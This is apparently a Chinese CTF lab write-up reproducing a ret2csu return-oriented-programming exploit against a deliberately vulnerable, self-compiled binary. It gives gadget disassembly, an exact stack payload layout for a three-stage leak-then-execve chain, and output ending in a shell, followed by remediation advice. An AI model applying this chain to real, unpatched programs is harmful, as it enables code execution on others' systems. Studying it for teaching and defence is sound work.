# 中级 ROP：ret2csu

## 一、题目与靶场

本题选自 ctf-wiki 中级 ROP 的 ret2csu，示例为 hitcon level5。

由于 glibc 2.34 起已删除 `__libc_csu_init`，现代工具链不再生成这对 gadget，因此按 wiki 示例那代 gcc 的指令序列手工重建 `labs/ret2csu/csu.S`，其指令编码与寄存器分配与示例完全一致：

```asm
40123b: mov  rdx,r13          ; wiki 示例中的 0x400600
40123e: mov  rsi,r14
401241: mov  edi,r15d
401244: call QWORD PTR [r12+rbx*8]
401248: add  rbx,0x1
40124c: cmp  rbx,rbp
40124f: jne  40123b
401251: add  rsp,0x8
401255: pop  rbx              ; wiki 示例中的 0x40061A
...
40125f: ret
```

靶场由 `vuln.c` 提供漏洞：`char buf[0x40]`，`read(0, buf, 0x200)`；编译参数为 `-no-pie -fno-stack-protector -O0`，最终保护状态是 Partial RELRO、无 canary、NX 开启、非 PIE。

## 二、漏洞点

`vuln()` 把最多 0x200 字节读入 0x40 字节的栈缓冲区，没有长度校验，属于典型的栈缓冲区溢出（CWE-121）。缓冲区到返回地址的偏移为 `0x48`。

本题的难点在于 64 位调用约定：参数经 `rdi/rsi/rdx` 传递，而程序中只有 `main` 与 `vuln`，不存在 `pop rdi; ret` 一类 gadget。可用的只有 `__libc_csu_init` 末尾两段指令：第一段弹出六个寄存器，第二段把 `r13/r14/r15d` 写入 `rdx/rsi/edi`，并以 `[r12+rbx*8]` 为目标发起调用。令 `rbx=0`、`rbp=1`，`add rbx,1` 之后 `cmp rbx,rbp` 相等，`jne` 不跳，流程进入 `add rsp,8` 的收尾：先吃掉 8 字节，再弹六个寄存器，共 0x38 字节，然后返回。于是"设置三个参数并调用任意函数"由两段 gadget 完成，且第一个参数只能取 32 位——这一限制直接决定了后面的三阶段设计。

## 三、ROP 复现结果

按 wiki 示例的做法分三步，全程只用 csu：

1. `write(1, write@got, 8)` 泄漏 libc 地址，随后返回 `main`；
2. `read(0, 0x404130, 16)` 把 `execve` 的地址和字符串 `"/bin/sh"` 写进可写的 `.bss` 区；
3. `execve(0x404138, 0, 0)`。

之所以需要第 2 步，是因为 csu 只能写 `edi` 的低 32 位，无法把 libc 中 `0x7f...` 处的 `"/bin/sh"` 作为参数；先把字符串搬到地址较低的 `.bss`，才能用 32 位的 `edi` 指向它。

每次调用的栈布局如下：

```text
[0x00 ~ 0x47]  b"A" * 0x48
[0x48]         0x401255         gadget1：pop rbx..r15 ; ret
[0x50]         0               rbx = 0
[0x58]         1               rbp = 1（保证只调用一次）
[0x60]         r12             被调函数槽（write@got / read@got / 暂存区）
[0x68]         r13             -> rdx（长度或 0）
[0x70]         r14             -> rsi（缓冲区或 0）
[0x78]         r15             -> edi（fd、0 或 0x404138）
[0x80]         0x40123b         gadget2：设参并调用
[0x88 ~ 0xb8]  b"B" * 0x38     add rsp,8 与六个 pop
[0xc0]         0x4011db        返回 main，准备下一阶段
```

运行结果（ASLR 每次不同，数值仅示例）：

```text
[*] gadget1=0x401255  gadget2=0x40123b  main=0x4011db  scratch=0x404130
[+] write 真实地址 = 0x7a226011c7f0
[+] libc 基址   = 0x7a2260000000  execve = 0x7a22600eeff0
[*] Switching to interactive mode
uid=1000(chenzhiwei) gid=1000(chenzhiwei) groups=...
```

> **【截图 1】靶场编译与保护检查**
>
> 采集命令：`bash labs/ret2csu/build.sh`，随后 `checksec --no-banner file labs/ret2csu/ret2csu`
>
> 画面应包含：编译成功提示，以及 RELRO / Canary / NX / PIE 四项判定。
>
> 待插入：`images/11_ret2csu_build.png`

> **【截图 2】三阶段利用获取 shell**
>
> 采集命令：`python src/exp_rop/ret2csu.py`，进入 shell 后执行 `id`
>
> 画面应包含：`gadget1=0x401255`、`write 真实地址`、`libc 基址` 三行，以及 `uid=1000(...)` 回显。
>
> 待插入：`images/12_ret2csu_shell.png`

## 四、修复建议与讨论

源码层面的根本修复是把 `read(0, buf, 0x200)` 改为 `read(0, buf, sizeof(buf))` 并检查返回值。只要写入长度受缓冲区约束，后续整条利用链都断在第一步。

编译层面应启用 `-fstack-protector-strong`（覆盖返回地址前必须先破坏 canary）、`-fPIE -pie`（使 gadget 地址随机化）与 Full RELRO。运行环境层面可启用 CET，`checksec` 显示本靶场为 "NO SHSTK & NO IBT"，启用后间接跳转目标必须为合法函数入口，csu 这种"跳进函数中段"的技巧会被拦截。

讨论部分记录三点。其一，两代编译器的 `__libc_csu_init` 寄存器分配不同：现代版是 `r14→rdx`、`r13→rsi`、`r12d→edi`、`call [r15+rbx*8]`，与 wiki 示例这版相反。因此 gadget 的参数顺序不能凭记忆套用，只能按机器码定位，这也是本题脚本不硬编码地址、而在函数体内按字节匹配的原因。其二，`.bss` 起点 0x404030 是 `stdout` 的 copy relocation，若照抄示例直接写入 `.bss` 起点，会把 `stdout` 指针覆盖成 `execve` 的地址，程序返回 `main` 后执行 `puts` 立即崩溃；本题把暂存区放到 `.bss + 0x100`（0x404130）即可，这一点在示例的二进制里恰好没有暴露。其三，"缺少 gadget"只提高利用成本，不构成安全边界，真正起作用的是随机化与控制流完整性。

## 五、复现命令与环境

```bash
bash labs/ret2csu/build.sh          # 编译靶场（脚本也会自动调用）
python src/exp_rop/ret2csu.py       # 运行 exploit，进入 shell 后执行 id
```

环境：WSL2 Ubuntu 24.04，64 位 glibc 2.39（`/lib/x86_64-linux-gnu/libc.so.6`），Python 3.12，pwntools 4.15.1，gcc 13。

## 六、参考

CTF Wiki：中级 ROP（ret2csu），https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/

pwntools 文档：https://docs.pwntools.com/
